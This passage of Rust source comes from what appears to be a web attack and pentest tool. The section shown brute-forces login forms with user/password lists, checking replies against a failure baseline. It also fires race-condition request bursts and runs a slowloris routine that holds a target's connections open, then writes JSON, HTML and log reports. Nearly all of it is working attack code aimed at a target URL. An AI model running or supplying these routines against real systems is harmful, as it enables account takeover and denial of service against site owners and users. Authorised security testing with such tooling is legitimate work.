        let fail = engine::send_post(&clients, &opts, &fail_body).await.ok();
        for u in &users {
            for p in &passes {
                let body = args.brute_data.replace("[USER]", u).replace("[PASS]", p);
                if let Ok(r) = engine::send_post(&clients, &opts, &body).await {
                    let low = r.body.to_lowercase();
                    let is_fail = low.contains("fail") || low.contains("invalid") || low.contains("incorrect");
                    let same_as_fail = fail.as_ref()
                        .map(|b| b.body == r.body && b.status == r.status)
                        .unwrap_or(false);
                    if !is_fail && !same_as_fail {
                        println!("{}[AUTH]{} {}:{} -> {} ({} bytes)", GREEN, RESET, u, p, r.status, r.len);
                        let fd = Finding {
                            tech: "brute".into(),
                            point: "credentials".into(),
                            url: opts.url.clone(),
                            method: opts.method.clone(),
                            payload: format!("{}:{}", u, p),
                            evidence: format!("HTTP {} differs from the failure baseline", r.status),
                            status: r.status,
                            length: r.len,
                        };
                        record(&mut findings, &mut log, fd, &status_filter, &args.save_response, &r.body);
                        creds += 1;
                    }
                }
            }
        }
        println!("[*] brute force: {} valid credential(s)", creds);
    }

    // ---- race condition ----
    if args.race {
        for point in &points {
            let res = race_test(clients.clone(), opts.clone(), point.clone(), args.workers.max(10)).await;
            let statuses: BTreeSet<u16> = res.iter().map(|r| r.0).collect();
            let lens: BTreeSet<usize> = res.iter().map(|r| r.1).collect();
            println!("[RACE] {}: {} request(s), statuses {:?}, lengths {:?}",
                     point.describe(), res.len(), statuses, lens);
            if statuses.len() > 1 || lens.len() > 1 {
                let fd = Finding {
                    tech: "race".into(),
                    point: point.describe(),
                    url: opts.url.clone(),
                    method: opts.method.clone(),
                    payload: "race burst".into(),
                    evidence: format!("{} distinct status(es), {} distinct length(s)", statuses.len(), lens.len()),
                    status: res.first().map(|r| r.0).unwrap_or(0),
                    length: res.first().map(|r| r.1).unwrap_or(0),
                };
                record(&mut findings, &mut log, fd, &status_filter, &args.save_response, "");
            }
        }
    }

    // ---- slowloris ----
    if args.slowloris {
        println!("[*] slowloris against {} for {}s ...", opts.url, args.slowloris_time);
        let held = slowloris(&opts.url, args.slowloris_time, args.workers.max(10)).await?;
        println!("[SLOW] {} connection(s) held open", held);
        if held > 0 {
            let fd = Finding {
                tech: "slowloris".into(),
                point: "connection".into(),
                url: opts.url.clone(),
                method: "GET".into(),
                payload: "partial headers".into(),
                evidence: format!("{} connection(s) kept open", held),
                status: 0,
                length: 0,
            };
            record(&mut findings, &mut log, fd, &status_filter, &args.save_response, "");
        }
    }

    // ---- reports ----
    report.findings = findings;
    report.stats = Stats {
        probes,
        errors,
        findings: report.findings.len(),
        dirs,
        credentials: creds,
    };
    report.finish();

    if let Some(p) = &args.json_out {
        std::fs::write(p, report.to_json())?;
        println!("[+] JSON report: {}", p.display());
    }
    if let Some(p) = &args.html_out {
        std::fs::write(p, report.to_html())?;
        println!("[+] HTML report: {}", p.display());
    }
    if let Some(p) = &args.log {
        std::fs::write(p, log.join("\n") + "\n")?;
        println!("[+] log: {}", p.display());
    }
    println!("\n[+] done: {} probe(s), {} error(s), {} finding(s)", probes, errors, report.findings.len());
    Ok(())
}
